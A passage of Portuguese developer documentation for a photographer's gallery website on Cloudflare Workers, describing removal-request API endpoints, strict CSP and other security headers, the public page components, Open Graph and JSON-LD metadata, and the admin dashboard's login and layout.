| GET | `/api/removal-requests` | Lista solicitações ordenadas por data desc. `?pastas=1` lê também a pasta do Instagram e a de vídeos dos projetos (Drive, mais lento) e as soma ao `noDrive` (6.29.0) |
| POST | `/api/removal-requests` | "Registrar pedido" (6.34.0, #535): o que chegou por WhatsApp, e-mail ou pessoalmente. `{link, motivo, recebidoEm, email, telefone, mensagem}`; o link tem de ser de uma foto que está numa galeria, o dia vai de hoje a 90 dias atrás (o prazo conta dele) e o contato é opcional. Nenhum e-mail sai. Devolve o pedido, com `method: 'fora'` |
| PUT | `/api/removal-requests/<id>/qual` | "Indicar a foto" (6.34.0): `{link}`, num pedido aberto que veio só com o número ou um arquivo. 400 se a foto não está em galeria nenhuma, 409 se o pedido já tem foto ou já foi resolvido |
| PUT | `/api/removal-requests/<id>/resolve` | Marca resolvida e envia e-mail "Solicitação atendida" ao requerente |
| POST | `/api/removal-requests/<id>/foto` | `{ocultar}`: uma foto removida a pedido que ainda aparece (`noAr`) sai de onde estiver (`true`) ou fica (`false`). 404 se o pedido não foi resolvido como removido |
| GET | `/api/galeria/ocultas-fora` | Fotos ocultas num projeto que ainda aparecem em outro: `[{ slug, id, oculta, aparece }]`; as de um pedido de remoção ficam de fora; 503 sem o D1 |
| POST | `/api/galeria/ocultas-fora` | `{slug, foto, ocultar}`: `true` oculta também nos outros projetos; `false` deixa assim e não lista mais. 404 se a foto não está oculta em `slug` |

### Erros

- `notFound()` retorna 404 com um HTML mínimo escuro tipo "404 / Página não encontrada / ← Voltar para a galeria".
- Qualquer exceção não tratada cai no `catch` do `fetch` e retorna 500 `"Erro interno."`.
- Helpers: `jsonOk(data, status=200)`, `jsonErr(message, status=400)`, `redirect(location)`.

### Headers de segurança

Toda a política vive em **`src/security.js`**, num lugar só. O motivo é o modo de
falha desses controles: eles não quebram quando estão errados, só param de
proteger em silêncio — um cabeçalho esquecido numa rota nova, duas respostas com
CSP diferente, o `no-store` que ficou de fora justamente do endpoint que devolve
o export de consentimentos.

Há três perfis, e cada rota só escolhe qual deles se aplica:

| Perfil | Onde | O que tem a mais |
| --- | --- | --- |
| `htmlSecurityHeaders()` | Páginas públicas | CSP estrita (nonce, sem `'unsafe-inline'` em `script-src`), COOP/CORP, `Reporting-Endpoints` |
| `adminHtmlSecurityHeaders()` | `/dashboard`, login | `no-store`, `X-Robots-Tag: noindex`, `Referrer-Policy: no-referrer` |
| `dataSecurityHeaders()` | JSON, CSV, texto, imagem | `default-src 'none'; sandbox`, `no-store` (salvo opt-in explícito) |

**O HTML sai pronto daqui (6.18.3).** Na saída do Worker, toda página passa por
`htmlSemTransformacao()`, que acrescenta `no-transform` ao `Cache-Control`. É o
jeito documentado de a Cloudflare não pôr nela o script de detecção de robôs
(`/cdn-cgi/challenge-platform/…`): ele travava o celular lento de 0,3 a 1,1 s e
gravava os cookies `cf_clearance` e `__cf_ob`. O mesmo cabeçalho desliga a
compressão da borda, então quem comprime é o Worker: ele põe `Content-Encoding`
(`br` ou `gzip`) conforme `request.cf.clientAcceptEncoding`, e o runtime faz o
resto. Quem não aceita nenhuma das duas recebe a página como antes.
Testes: `tests/sem-transformacao.test.js`; no ar: `scripts/olha-producao.mjs`.

Baseline presente em **qualquer** resposta, inclusive 404 e 500 — uma página de
erro sem `nosniff` continua sendo conteúdo servido pela nossa origem:

```
X-Content-Type-Options: nosniff
X-Frame-Options: DENY
Strict-Transport-Security: max-age=63072000; includeSubDomains
Permissions-Policy: <lista longa de negações explícitas>
Origin-Agent-Cluster: ?1
X-Permitted-Cross-Domain-Policies: none
```

O `Permissions-Policy` é longo de propósito: uma lista curta ("camera, mic,
geolocation") só nega três coisas, e qualquer API nova do browser nasce liberada.

`upgrade-insecure-requests` continua na CSP: o browser converte qualquer
`http://` para `https://`, eliminando "mixed content" se um link antigo de foto
tem protocolo inseguro no KV. Em paralelo, `toHttps()` normaliza ao salvar e
`safeUrl()` sanitiza no ponto de uso.

**COEP fica de fora** deliberadamente: `require-corp` apagaria a galeria, já que
o `lh3.googleusercontent.com` não envia CORP. **HSTS sem `preload`**: é
compromisso de domínio inteiro, praticamente irreversível, e portanto decisão do
dono — não efeito colateral de um commit.

#### CSP: uma política só, a estrita

Toda página HTML sai com **um** `Content-Security-Policy`, o de
`contentSecurityPolicy()` — a estrita, desde o #126. (Até então eram dois: a
aplicada, com `'unsafe-inline'`, e a estrita em `Content-Security-Policy-Report-Only`,
lado a lado enquanto os handlers inline saíam do HTML. O Report-Only foi
removido: mandar os dois repetiria cada relatório e cada mensagem de console.)

- O `script-src` é `'self'`, o `'nonce-…'` da requisição e as duas origens que o
  site carrega de propósito (Turnstile, e o beacon da Web Analytics por host).
  **Sem `'unsafe-inline'`** e sem `'strict-dynamic'`: um `<script>` sem nonce, um
  atributo `onclick="…"` e um URL `javascript:` não executam. Todo `<script>`
  inline leva `nonce="…"`, e os eventos são ligados por delegação
  (`data-onclick`, `data-action`).
- **Um nonce faz o browser descartar o `'unsafe-inline'`** (CSP Level 3):
  `'unsafe-inline' 'nonce-abc'` é só `'nonce-abc'`. Por isso recolocar o
  `'unsafe-inline'` "para destravar uma página" não destrava nada — só faz o
  texto da política mentir. Script que não roda se conserta dando o nonce a ele;
  handler, trocando-o por listener delegado. O espelho vale para estilo: o
  `style-src` tem `'unsafe-inline'` e **nunca** nonce, senão todo `style="…"`
  morre. Esse tipo de defeito já passou com a suíte inteira verde (um nonce numa
  política que ainda dependia de `'unsafe-inline'` matou ~63 handlers): um teste
  sobre a *string* da política não enxerga a semântica dela.
- A política aplicada **continua relatando** (`report-uri /api/csp-report` e
  `report-to csp`, com o `Reporting-Endpoints`): uma violação em produção — um
  script que escapou do nonce, ou a extensão de navegador de um visitante, que é
  ruído conhecido — chega ao log como `csp-violation`.

Como se sabe que funciona: `tests/rendered-pages.test.js` reprova qualquer atributo
`on…=`, URL `javascript:` ou `<script>` sem o nonce em **toda** página renderizada;
`tests/security.test.js` prende a política (e que há um cabeçalho só); e os
roteiros de navegador (`verifica:painel`, `:galeria`, `:evento`, `:previa` e
`:navegador`) servem cada página com os cabeçalhos de verdade e reprovam com
**qualquer** mensagem de CSP no console (`scripts/vigia-csp.mjs`; cada roteiro
abre com uma página-canário que prova que o vigia enxerga uma violação e que a
política a bloqueia). A CI recusa um `<script>` sem nonce no código-fonte
(`security.yml`), e o smoke do deploy recusa um `script-src` com
`'unsafe-inline'` ou sem nonce (`scripts/smoke.sh`).

---

## Páginas públicas

Todas as páginas públicas (`/`, `/<slug>`, `/sobre`, `/equipamentos`, `/termos`, `/privacidade`, `/suporte`, `/legal` e `/legal/<documento>`) compartilham um rodapé gerado por `footerLegalLinksHTML()` (`src/utils.js`): links Sobre/Equipamento/Suporte/Legal/Código-fonte + linha de copyright com o ano calculado em tempo de request (`© {ano} Luca Ferriani Chala. Todos os direitos reservados.`, com o nome levando a lucafchala.com; sempre correto, sem cron). A função não tem ponto de extensão: já teve um parâmetro `extra`, usado por um único chamador (o "Ver tour novamente" da página de projeto), e ele saiu junto com o tour — rodapé que varia por página é exatamente o que este bloco compartilhado existe para impedir. "Sugestões" propositalmente **não** entrou nesse rodapé (ficaria apertado); vive só no aviso de nova interface, abaixo. A galeria e a página de projeto também mostram, no topo, um **aviso dispensável de "nova interface"** (`updateBannerHTML()`, mesmo `src/utils.js`) com links "Reportar" e "Tem uma sugestão?" para `/suporte?tema=bug` e `/suporte?tema=sugestao` (pré-preenchem a mensagem do formulário); a dispensa é lembrada via `localStorage['fotos:update_banner_dismissed']`, por página (cada uma escuta o próprio botão de fechar). Todas as oito páginas também trazem, comentados no `<head>` (sem efeito nenhum até serem descomentados e preenchidos com um ID real), placeholders prontos pra Microsoft Clarity; a galeria ganha ainda um placeholder de verificação do Google Search Console.

Todas as páginas públicas respeitam **`prefers-color-scheme`** automaticamente — sem toggle manual (o experimental foi removido em fase anterior e não volta). Cada arquivo declara seu próprio conjunto de variáveis CSS (`:root{...}` + `@media(prefers-color-scheme:light){:root{...}}`), sem CSS compartilhado entre páginas — mesmo padrão de "cada página é seu próprio template literal" já usado no resto do projeto. Chrome sobreposto a uma foto (pill de voltar, setas/dots/contador do carrossel, badges do card) fica sempre escuro/translúcido nos dois temas, porque a função dele é contraste contra a foto, não contra a página. Os botões de CTA ("Acessar fotos", "Ir para o Drive", "Enviar mensagem") usam a cor de destaque dourada como fundo nos dois temas (`--cta-bg`/`--cta-text`) — mesma cor de marca em vez de inverter pra uma pílula preto/branco conforme o tema. O dashboard admin **não** foi incluído nesse trabalho — continua só escuro.

### `/` — Galeria (`src/ui/gallery.js`)

- Header com o logo `fotos · Luca F. Chala` (tema claro/escuro automático via `prefers-color-scheme`, sem toggle).
- Busca por título/URL/categoria + filtro de status + **filtro de categoria** (`<select>`), todos client-side sobre os eventos já carregados — sem requisição nova a cada busca/filtro. Busca e categoria ficam refletidas na URL (`?q=...&cat=...`, via `history.replaceState()`, sem reload) e a posição de rolagem + quantidade carregada ("Carregar mais") ficam em `sessionStorage['fotos:gallery_state']` — voltar da página de um evento (botão Voltar do navegador, ou o pill "todos os projetos", que também carrega o filtro) restaura tudo em vez de resetar a busca.
- **Carregar ao rolar (4.5.0).** Um `IntersectionObserver` vigia o botão "Carregar mais" com 600 px de folga embaixo (`rootMargin`); quando ele chega perto da tela, mostra mais um lote (`BATCH`, 12), como o clique. Com busca ou filtro ativos, ou tudo à mostra, não dispara. Se depois do lote o botão continua à vista (tela alta), o observador volta a vigiá-lo e carrega de novo. O botão fica para teclado e para navegador sem `IntersectionObserver`.
- Grid **estilo masonry** (CSS Grid com `grid-auto-rows` numa unidade fina + `layoutMasonry()` calculando quantas "linhas" cada card ocupa a partir da altura real do conteúdo), não mais um grid de proporção fixa: cada thumbnail segue a proporção real da foto, sem cortar fotos retrato numa caixa pensada para paisagem. Ao contrário de uma abordagem por `column-count` (que preenche coluna por coluna), o Grid preenche linha por linha na ordem do DOM, então a ordem de leitura continua previsível (item 2 sempre ao lado do item 1, não em qualquer coluna que a aritmética decidir). Recalcula no carregamento de cada imagem (inclusive as `loading="lazy"` fora da tela) e no resize, com `align-items:start` garantindo que a altura lida seja sempre a real, nunca uma esticada de um cálculo anterior. Os placeholders "em breve" (ícone/capa borrada) continuam com proporção fixa — não há foto real ali para respeitar.
- Cada card mostra: thumbnail (com shimmer loader animado enquanto carrega), data formatada em PT-BR ("12 de maio de 2025"), título (maior que antes) e tag de categoria — **sem descrição** (o campo `shortDescription` foi removido do modelo de dados).
- Eventos com `pinned: true` ocupam toda a largura (grid-column 1/-1, hero 16:9) e ganham o texto "Em destaque". Desde a 4.6.0 o card em destaque é só de outra cor, sem borda: `--bg-destaque` (dourado claro no tema claro, dourado escuro no escuro) e `--destaque-texto` no "Em destaque", para manter 4,5:1.
- Eventos com `comingSoon: true` mostram badge "em breve" no canto, ícone de relógio no lugar do thumb.
- Eventos com `visible: false` são filtrados fora.
- Ordenação: pinned primeiro, depois por `date` desc (fallback `createdAt`).
- Footer com link para Instagram (@lucafchala) + o bloco de rodapé compartilhado descrito acima.

### `/<slug>` — Página de projeto (`src/ui/event.js`)

Arquivo grande (~40 KB) porque inclui HTML + CSS + JS inline. Componentes:

- **Banner de novas fotos** (se `photosAlert.active` e dentro da janela de expiração): "Novas fotos adicionadas — há X minutos/horas/dias", atualizado em JS a cada 60s.
- **Fotos de capa por aparelho**: a 1ª foto vem num `<picture>` com `srcset` 800/1200/1600 (`sizes="100vw"`) em WebP e JPEG; o navegador escolhe a menor largura que cobre a tela em **pixels físicos** antes de qualquer JS rodar. O carrossel e o lightbox usam a mesma escada para cada foto (`fotoUrl()`, refeita a cada troca com a janela de agora — celular deitado pede mais), WebP decidido por decodificação de verdade (não por user-agent — Android e iPhone pelo mesmo critério). Duplo toque no lightbox pede `=w2400` para todos. Com economia de dados (`navigator.connection.saveData`) ou 2G, as vizinhas não são pré-carregadas — a foto da vez continua na mesma qualidade. Medido em out/2026: celular baixava 3 × `=w1600` (~756 KiB cada) só para abrir a página. `npm run verifica:evento` confere tudo isso por aparelho.
- **Capas pela rota do site (6.13.0, #137)**: `capaDoSite()` (`src/foto-rota.js`) troca o endereço do lh3 por `/f/<id>/<largura>[j]?k=<slug>.<assinatura>` (`j` = JPEG). `assinadorDeCapas()` (`src/foto-copias.js`) assina antes de montar o HTML, e só o que a rota serve ao público: "Em breve" e URL de fora do Google seguem como antes; a capa oculta não sai em lugar nenhum (6.13.1). Se a imagem falhar, o ouvinte de `error` da página (`voltaCapa`) pede a mesma foto, largura e formato ao lh3, e o carrossel para de usar a rota até recarregar. `CAPAS_NO_SITE = "0"` desliga. Desde a 6.14.1 a **home** (grade e destaque) faz o mesmo: `assinaturasDasCapas()` assina os álbuns listados, e a volta ao lh3 mora em `perfBootScript()` (`src/utils.js`), imagem por imagem. O **cartão de link** da home e da página do projeto usa `/f/<id>/og` (`capaDoCartaoDeLink()`): o recorte 1200×630 em JPEG, com cópia em `w/<id>/og.jpg`. Desde a 6.18.2 o cartão da **galeria, do índice e do álbum** também (`cartaoPeloSite()`), sempre pela rota, como as fotos deles: quem diz o que pode sair é a assinatura da página, e `CAPAS_NO_SITE` não mexe nisso. Só a espera ("Em breve") continua no lh3 para o `og:image`.
- **Hero**: sem mais a barra "todos os projetos" acima da foto (antigo `<header>` removido) — um pill semitransparente com blur (`.back-pill`), sobreposto no canto superior esquerdo do hero, leva de volta para `/` (carregando o filtro da galeria de onde veio, se aplicável — ver seção da galeria), legível sobre qualquer foto. Se `comingSoon`, mostra placeholder com ícone de relógio + "Em breve". Se 0 fotos, ícone de câmera. Se 1 foto, hero único. Foto única e carrossel ficam numa **caixa 3:2 (teto de 72vh) reservada antes de a foto chegar**, com a foto inteira dentro (`object-fit: contain`, nunca cortada) — sem ela a página descia quando a capa carregava (CLS 0,334 no PageSpeed, #141); desde a 4.1.0 (#254) a caixa tem a **proporção medida** da capa (`capasProporcao`: largura/altura por ID do Drive, medido em `imageMediaMetadata` quando o dono cria ou salva o evento — `medeCapas` em `src/drive.js`, uma chamada por capa *nova*, nenhuma por visita; carrossel usa a mediana, para a caixa não mudar de altura entre fotos; `proporcaoDaCapa` em `src/ui/event.js`). Capa sem medida (chave do Drive ausente, erro da API, evento antigo ainda não salvo) cai no 3:2 de antes. O restore de backup filtra o campo por `normalizaProporcoes`. Se ≥ 2, **carrossel** com botões anterior/próxima, dots, contador (1/N), e swipe touch (`touchstart`/`touchend` com threshold 40px). Tocar/clicar em qualquer foto de preview abre um **lightbox** em tela cheia (setas/swipe para navegar, double-tap ou duplo clique para zoom 2.2×, Escape/fundo/botão fecha) — é só visualização das fotos de prévia já embutidas na página, não tem download nem substitui o fluxo do Drive.
- **Conteúdo**: data, título grande, descrição longa opcional (`white-space: pre-wrap`, sem espaço morto quando ausente), botão "Acessar fotos" (pulso sutil de atenção se ficar ~11s sem clique).
- **Modal "Acessar fotos"** (gate real, verificado no servidor): termos + botão de acesso aparecem **juntos e imediatamente** ao abrir — o Turnstile já foi pré-carregado de forma invisível assim que a página abriu (`execution:'execute'`), então normalmente já está pronto; não há mais uma tela de "Carregando…" escondendo os termos. O botão fica visível mas com cor "desabilitada" até o link real chegar; o ícone vira um spinner assim que os termos/declaração são aceitos — não só durante a requisição, mas também no intervalo em que só falta o Turnstile liberar um token (`maybeFetchDriveLink()` acende o spinner nos dois casos). O botão continua clicável nesse intervalo (não trava por CSS); clicar antes de aceitar os termos faz a caixa de aceite piscar e mostra "você precisa aceitar os termos e declarações primeiro" por ~3,5s, e clicar depois de aceitar mas antes do link estar pronto mostra "só um instante, o acesso ainda está carregando" pelo mesmo período (mensagens só aparecem reagindo ao clique, nunca ficam fixas). Assim que Turnstile + Termos estão OK, o link real é buscado automaticamente em `POST /api/drive-link` (sem esperar clique extra); uma vez pronto, um pulso sutil chama atenção se ficar alguns segundos sem clique. Erro de verificação mostra mensagem compacta com opção de tentar de novo **ou receber um código por e-mail** (último recurso, `/api/drive-code`) — a página repete sozinha **uma** vez num erro comum e nunca num 429; no 429 (público inteiro no mesmo Wi-Fi), mostra "Muita gente acessando agora — liberando em N s" e tenta de novo no tempo que o servidor mandou (`Retry-After`), no máximo 5 vezes. Se o Turnstile já falhou antes de o modal abrir (VPN), o modal abre com a opção do código à vista — a linha de contato de emergência ("fale comigo" / "me chame no WhatsApp") usa o mesmo tom vermelho-erro (`.dv-contact` casa com `.dv-msg`), em vez de destoar com uma cor separada. Se um bloqueador de anúncios impede o carregamento do Turnstile, exibe um aviso pedindo para desativá-lo / ativar o JavaScript — o acesso ainda é possível por um caminho mais fraco (sem captcha, rate-limit próprio mais restritivo, auditado como não-verificado), decisão consciente para não travar a entrega a esse público (ver seção LGPD e `SECURITY.md`). A caixa "Antes de acessar" mostra a dica de não tirar print, um aviso permanente para **não compartilhar o link do Drive diretamente** (usar o botão Compartilhar do rodapé, que manda a página do projeto com o mesmo controle de acesso), o botão de crédito do Instagram e (se definido) `eventCredits`; depois do botão, uma dica explica como baixar tudo de uma vez no Drive (selecionar tudo + "Fazer download"). O clique final chama `trackDrive()` antes de abrir o Drive em nova aba.
- **Créditos**: link com a logo real do Instagram levando para @lucafchala ("Marque-me"), (opcional) `eventCredits` como "Em colaboração com: <valor>" — cobre instituição, fotógrafo colaborador ou projeto parceiro, não só outro fotógrafo — e link extra do projeto. Nesta seção o Instagram entra como mais uma linha da lista de créditos (mesmo alinhamento/espaçamento, sem o cartão/pill isolado); no modal de acesso ("Antes de acessar") ele continua com o visual de botão de destaque, contexto onde faz sentido chamar mais atenção.
- **Footer**: duas camadas visuais — ações em destaque (Compartilhar/WhatsApp, Copiar link, "Solicitar remoção de foto", texto/contraste mais fortes, sem aparência de botão pill) e os links legais de baixo contraste (Sobre/Equipamento/Suporte/Legal/Código-fonte, via `footerLegalLinksHTML()`) + copyright, via o bloco de rodapé compartilhado.
- **Sem trilha visível** (4.6.0, pedido do dono): o `Início · <ano> · <título>` saiu do topo do `<main>`; a volta é o `.back-pill` sobre a foto. O `BreadcrumbList` do JSON-LD continua (é para buscadores, não aparece).
- **Janela da galeria** (4.7.0): com pasta do Drive e fora do "em breve" (`temGaleria`), público ou família, "Ver e baixar as fotos" (e a barra fixa do celular) chama `openGaleria`, que abre `#modal` no modo galeria (classe `modo-galeria`). Uma janela só, dois modos: `.so-galeria` e `.so-drive` somem no modo do outro, e `setModoModal()` troca sem fechar. O modo galeria mostra "Como funciona" (`.passos-baixar`, três passos, mais redes sociais ou tamanho máximo e Salvar no Fotos) e **Abrir a galeria** (`#galeria-link`). No público (`galeria-livre`) o link é direto e o aceite (`.gate-aceite`) some; o portão só arma no modo Drive. Na família o link fica dentro de `#drive-links-wrap`, trancado e com o carregando do Drive até o `/api/drive-link` devolver o passe (`galeriaUrl`); sem passe, o clique leva ao modo Drive. "Prefere o Google Drive?" troca para o Drive mantendo o aceite. Sem pasta do Drive, só o botão do Drive, como antes.
- **Sem modo apresentação** (4.6.0): o botão "Apresentação" (#212), que girava as fotos de capa em tela cheia, saiu (ninguém usava). `tests/slideshow.test.js` prende a remoção.
- **Modal de remoção**: formulário com:
  - Radio: identificar foto por número, link direto ou upload (até 2 MB).
  - E-mail (obrigatório, regex), telefone (obrigatório, 10–13 dígitos).
  - Motivo (obrigatório): os mesmos três da galeria. "Sou responsável por um menor" dá prioridade ao pedido.
  - Mensagem opcional.
  - Aviso LGPD curto: "Seus dados (e-mail e telefone) são usados exclusivamente para processar esta solicitação."
  - **Turnstile** obrigatório; como o token é de uso único, o widget é **resetado automaticamente** após uma falha de envio (evita o loop de 403 ao tentar de novo com token gasto). A leitura do arquivo de upload é protegida (erro amigável em vez de falha silenciosa).
  - Submete via fetch para `/api/removal-request`. Sucesso troca o conteúdo da modal por uma tela verde com check.
  - **Bloqueador de anúncios / JS desativado**: se o script do Turnstile não carrega, a modal mostra um aviso (desative o bloqueador, ative o JavaScript, botão de recarregar) e mantém o envio desabilitado — a solicitação exige a verificação server-side.

### `/suporte` — Página de suporte (`src/ui/support.js`)

- Header com link "Voltar".
- Botões grandes: WhatsApp (`wa.me/5511989211178`) e e-mail (`mailto:suporte@lucafchala.com`).
- Divisor "ou envie uma mensagem".
- `?tema=` na URL pré-preenche a mensagem do formulário via `TEMA_PREFILLS` em `src/index.js` — `bug` (link "Reportar" do aviso de nova interface) e `sugestao` (link "Sugestões" do mesmo aviso e do rodapé). Cosmético; nunca confiado no servidor além do texto inicial.
- Formulário POST para `/api/suporte` (form-data, sem fetch — degrada para HTML puro). Campos: nome (opcional), e-mail (opcional, vira `reply_to` se preenchido), mensagem (obrigatório, ≤ 2000 chars). **Turnstile** obrigatório; o botão fica desabilitado até a verificação passar, com **fallback** que o reabilita se o script for bloqueado, mais guarda anti-duplo-envio.
- Após envio, a página é recarregada e mostra caixa verde "Mensagem enviada!". Em caso de erro, **nome/e-mail/mensagem são preservados** (re-renderizados escapados) para não perder o texto digitado.
- Erros (campos vazios, rate limit, Turnstile) mostram caixa vermelha. Se um ad-blocker bloqueia o Turnstile, aparece um aviso para desativá-lo / ativar o JS (ou usar WhatsApp/e-mail); um banner `<noscript>` cobre o caso de JavaScript totalmente desativado.

### `/sobre` e `/equipamentos` (`src/ui/about.js`, `src/ui/gear.js`)

Páginas estáticas simples, sem dados dinâmicos — mesmo esqueleto (header com link "Voltar", `<main>`, rodapé compartilhado). `/sobre` (bio curta + como funciona o trabalho + contato) já existia escrita mas ficava fora do ar de propósito enquanto o texto era revisado; está publicada agora. `/equipamentos` é nova: lista o equipamento fotográfico (câmeras, lentes, acessórios etc.) em seções `<h2>`/`<h3>` + listas. Ambas entram no `sitemap.xml` e no rodapé compartilhado.

---

## Cartão de pré-visualização do link (Open Graph)

É por WhatsApp que um link de projeto se espalha, e o que o destinatário vê
antes de tocar é o **cartão** — não a página. O cartão é montado só a partir do
`<head>`: nenhum script roda no scraper.

Um bloco só, `socialMetaHTML()` em `src/utils.js`, monta o conjunto para todas
as páginas públicas. Antes cada `<head>` tinha o seu, e eles divergiram: a
página de projeto não tinha nem `<meta name="description">`, `/privacidade`,
`/termos` e `/suporte` não tinham tag de Open Graph nenhuma, e nenhuma delas
declarava `og:site_name` ou o tamanho da imagem.

### O que cada tag resolve

| Tag | Para quê |
| --- | --- |
| `og:image:width` / `height` | Decide entre o **cartão grande** (foto no topo, ocupando a largura da bolha) e a miniatura quadrada ao lado do texto. Sem as dimensões declaradas o WhatsApp precisa baixar a imagem para medir, e quando o download é lento ou falha ele cai na miniatura |
| `og:site_name` / `og:locale` | Linha de origem do cartão e idioma |
| `twitter:*` | Twitter/X e Discord ignoram parte das `og:` e leem estas |
| `name="description"` | O mesmo texto serve ao resultado de busca — separados, um envelhece sem que o outro acuse |

`ogImageFor()` recorta a capa em **1200×630** pedindo `=w1200-h630-c` ao
`lh3.googleusercontent.com`. O recorte é o ponto: o scraper recortaria de
qualquer jeito, mas assim as dimensões são **conhecidas na hora de renderizar o
HTML** e podem ir declaradas. URL de outro host volta intacta e **sem**
dimensões — prometer 1200×630 de uma imagem de tamanho desconhecido é pior que
não prometer nada, e o cartão cai para `summary` de propósito. O PNG servido em
`/og-coming-soon.png` já tem exatamente essa medida, então o projeto "em breve"
segue o mesmo caminho.

O endereço que vai na página é o do site, `/f/<id>/og` (`cartaoPeloSite()`, #137;
galeria e álbum desde a 6.18.2): o robô do WhatsApp nem sempre consegue a foto no
lh3, e o cartão saía só com texto. Foto que a página não assinou cai no lh3.

### A descrição

Os **fatos primeiro**, o texto livre depois (`previewDescription()`). O WhatsApp
mostra cerca de duas linhas antes de cortar, então o que o destinatário procura
tem de vir antes da descrição do projeto — invertido, o que sobra na tela é o
começo de um parágrafo genérico.

Na página de projeto, na ordem: `Em breve` (se for o caso), a data, **`Em
colaboração com <eventCredits>`**, a categoria e `Acesso restrito` (para
`accessType` `private` ou `family`), e só então a descrição longa, cortada no
espaço para caber em 200 caracteres:

```
15 de janeiro de 2026 · Em colaboração com Colégio Santa Cruz · Formatura — Colação de grau, do café da manhã ao baile.
```

O crédito vem logo depois da data porque é a primeira informação que se procura
quando o projeto é de uma instituição — e porque o WhatsApp corta o resto. A
home resume o acervo em vez de repetir o título (`28 projetos · Formatura,
Casamento, Ensaio · 2019–2026`).

### JSON-LD

A página de projeto emite um array com dois nós: o `BreadcrumbList` que já
existia e um **`PhotoGallery`** com os mesmos fatos do cartão — `datePublished`,
`genre`, `author` e `creditText` com o colaborador. `creditText`, e não
`contributor`, porque o campo do painel aceita tanto instituição quanto
fotógrafo colaborador ou projeto: declarar `Organization` onde pode haver
`Person` seria afirmar o que não se sabe.

**Uma pessoa, um `@id`.** O `author` da galeria, o da página de projeto e o
`ProfilePage` de `/sobre` usam `PERSON_LD` (`src/utils.js`), cujo `@id` é
`https://lucafchala.com/#person` — o mesmo `Person` que a home declara com as
redes em `sameAs`. É isso que faz o buscador juntar fotos, home e chaves numa
entidade só quando alguém pesquisa o nome. O `name` também é o de lá, por
extenso (6.18.2). Mudar o `@id` ou o `name` exige mudar lucafchala.com e
keys.lucafchala.com juntos. `/sobre` só emite o bloco quando
recebe o nonce do CSP (`aboutHTML(agenda, nonce)`).

**A busca pelo nome (6.18.0).** `PERSON_LD_COMPLETO` é a mesma pessoa com as
partes do nome e o @ em `alternateName` e os perfis em `sameAs`; vai na home e em
`/sobre`. O `PERSON_LD` curto continua no resto, porque a galeria o repete em
cada foto. O nome completo também está escrito onde se lê: a descrição da home,
o título de `/sobre` e o rodapé de todas as páginas.

**Quem assina a página (6.18.2).** O título da galeria, do índice e do álbum
termina com `· Luca F. Chala`, e a descrição diz "por Luca F. Chala", só quando a
página tem foto dele. Num projeto cuja linha `* = Nome` dos créditos dá as fotos
à turma, o nome não entra (`projetoDoAutorPadrao()` e `ehOAutorPadrao()`,
`src/drive.js`). Crédito que começa com o nome dele ("Luca F. Chala - Fotógrafo")
conta como dele: o texto fica como foi escrito, e os dados para a busca apontam
para o mesmo `Person`. Álbum com domínio próprio mostra só o nome do álbum.

**A foto para o Google (6.18.2).** Cada `ImageObject` leva `contentUrl` no
domínio da galeria (`fotoParaBuscador()`, `src/foto-rota.js`), `creator`,
`creditText` e `copyrightNotice`: é o que faz o Google Imagens mostrar o crédito.
`license` fica de fora de propósito: ela põe o selo "Licenciável" na foto e
convida a pedir uso comercial, e boa parte das fotos é de menores.

**O nome do site no resultado.** O Google o lê do `WebSite` na raiz do domínio,
e só ali: a home declara `SITE_NAME`, e o álbum com domínio próprio declara o
título dele (`marcaDoAlbum(slug).nome`), quando está aberto à busca.

A suíte `tests/rendered-pages.test.js` renderiza cada página pública e parseia o
`<head>` que saiu — uma página que esqueça de chamar `socialMetaHTML()` volta a
ser um link sem cartão, e nada mais no projeto acusaria.

---

## Painel administrativo `/dashboard`

Renderizado por `src/ui/dashboard.js` — `loginHTML()` e `dashboardHTML()`; a mesma URL serve uma ou outra conforme a sessão. Desde out/2026 o painel é **em blocos** (#220), pensado para o celular, que é onde o dono mais o usa. Continua template string servida pelo Worker, sem build, sem handler inline (a CSP estrita depende disso: tudo por `data-onclick`/`data-action` delegados) e sem escrita a mais no KV.

> **A referência completa é [`docs/PAINEL.md`](./PAINEL.md)**: o mapa de cada seção e bloco, o endpoint de cada ação, como o card de evento é montado (e as duas regras dele), o passo a passo para acrescentar um campo ao formulário, as decisões de acessibilidade e de celular, as armadilhas e como verificar. O que segue é o resumo.

### Login

- Sem credencial no KV (`admin_password`) **e** sem o secret `ADMIN_PASSWORD`, `GET /dashboard` responde 503 "Painel não configurado": **não existe** tela de "criar senha" nem cadastro no primeiro acesso (ver "Configuração").
- Com credencial, a tela tem um campo de senha e o widget Turnstile; o botão "Entrar" habilita quando o widget devolve o token (se ele não carregar em 5 s — bloqueador de anúncios —, habilita com um aviso). Três avisos possíveis: "Senha incorreta" (`?error=1`; é também o que aparece quando o limite por IP estoura: 10 tentativas a cada 10 min e 60 por dia), verificação anti-robô recusada (`?error=ts`) e banco indisponível (`?error=kv` — a senha pode estar certa).
- `POST /dashboard/login` grava a sessão em KV e define o cookie `__Host-session` (HttpOnly, Secure, SameSite=Strict, 24 h; 2 h sem uso derrubam). Detalhes em [Autenticação e segurança](#autenticação-e-segurança).

### Estrutura

Uma `<nav>` só, com seis seções — **Projetos**, **Pedidos** (com o selo de pendentes), **Métricas**, **Contas**, **Entre Nós** e **Ajustes** —, cada uma numa `<section>`. No computador (≥ 900 px) ela é a barra lateral, com a marca no topo e "Ver site"/"Sair" no pé; no celular a *mesma* nav vira a barra de baixo (ao alcance do polegar) e a marca com "Ver site"/"Sair" ficam numa barra de cima — só o CSS muda de lugar, nada é desenhado duas vezes. A seção aberta é lembrada em `sessionStorage` (`painel:secao`): recarregar a página volta para ela. Dentro de cada seção tudo é **bloco** (`.bloco`): título, uma frase do que faz e os controles.

#### Seção Eventos

- **Cabeçalho**: título, contagem, "Selecionar vários" e "+ Novo evento".
- **Filtros** num bloco só: busca (título, URL ou categoria), categoria (`<select>`) e **chips de status** de um toque — Todos, Ativos (sem arquivados), Em edição, Em revisão, Entregues, Arquivados (botões com `aria-pressed`). Os três combinam, tudo no navegador sobre os eventos já carregados.
